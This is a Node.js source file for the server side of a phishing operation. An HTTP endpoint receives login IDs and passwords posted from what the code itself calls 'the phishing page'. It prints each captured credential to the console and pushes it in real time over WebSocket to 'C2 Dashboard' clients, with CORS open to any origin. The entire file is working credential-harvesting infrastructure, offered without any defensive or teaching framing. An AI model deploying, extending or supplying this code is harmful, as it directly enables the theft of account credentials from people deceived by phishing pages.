/* server.js */
const http = require('http');
const WebSocket = require('ws');

// 1. HTTP Server listens for credential POST requests
const HTTP_PORT = 3000; 

// 2. WebSockets Server broadcasts data to the C2 Dashboard
const WS_PORT = 8080; 

// Store a set of connected WebSocket clients (your dashboards)
const clients = new Set();

// =========================================================
// 1. WebSocket Server (C2 Dashboard Feed)
// =========================================================

const wss = new WebSocket.Server({ port: WS_PORT });

wss.on('connection', ws => {
    // Add the new client to the set
    clients.add(ws);
    console.log(`[WS] New C2 Dashboard connected. Clients: ${clients.size}`);

    ws.on('close', () => {
        // Remove the disconnected client from the set
        clients.delete(ws);
        console.log(`[WS] C2 Dashboard disconnected. Clients: ${clients.size}`);
    });

    ws.on('error', error => {
        console.error(`[WS] WebSocket Error: ${error}`);
    });
});

console.log(`WebSockets Server (C2 Dashboard) running on port ${WS_PORT}`);

// Function to send captured data to all connected dashboards
function broadcastCredentials(data) {
    const dataToSend = JSON.stringify(data);
    clients.forEach(client => {
        // Only send if the connection is open
        if (client.readyState === WebSocket.OPEN) {
            client.send(dataToSend);
        }
    });
}

// =========================================================
// 2. HTTP Server (Credential POST Listener)
// =========================================================

const httpServer = http.createServer((req, res) => {
    // Allow ALL requests (required for local development/testing)
    res.setHeader('Access-Control-Allow-Origin', '*'); 
    res.setHeader('Access-Control-Allow-Methods', 'POST, OPTIONS');
    res.setHeader('Access-Control-Allow-Headers', 'Content-Type');

    // Handle initial CORS pre-flight request
    if (req.method === 'OPTIONS') {
        res.writeHead(204);
        return res.end();
    }

    // Process the POST request from the phishing page
    if (req.url === '/submit' && req.method === 'POST') {
        let body = '';
        
        req.on('data', chunk => {
            body += chunk.toString(); // convert Buffer to string
        });

        req.on('end', () => {
            try {
                const data = JSON.parse(body);
                console.log('-------------------------------------------');
                console.log(`[HTTP] Credential Captured:`);
                console.log(`  Login ID: ${data.loginID}`);
                console.log(`  Password: ${data.password}`);
                console.log(`  Timestamp: ${new Date(data.timestamp).toLocaleString()}`);
                console.log('-------------------------------------------');

                // Broadcast the captured data to all connected C2 Dashboards (Port 8080)
                broadcastCredentials(data);

                // Send a simple, successful HTTP response (200 OK) back to the capture page
                res.writeHead(200, { 'Content-Type': 'application/json' });
                res.end(JSON.stringify({ message: "Data received and saved." }));
            } catch (error) {
                console.error('[HTTP] Error parsing POST body:', error);
                res.writeHead(400, { 'Content-Type': 'text/plain' });
                res.end('Bad Request');
            }
        });
    } else {
        // Default response for any other request
        res.writeHead(404, { 'Content-Type': 'text/plain' });
        res.end('Not Found');
    }
});

httpServer.listen(HTTP_PORT, () => {
    console.log(`HTTP Capture Server (POST /submit) running on port ${HTTP_PORT}`);
});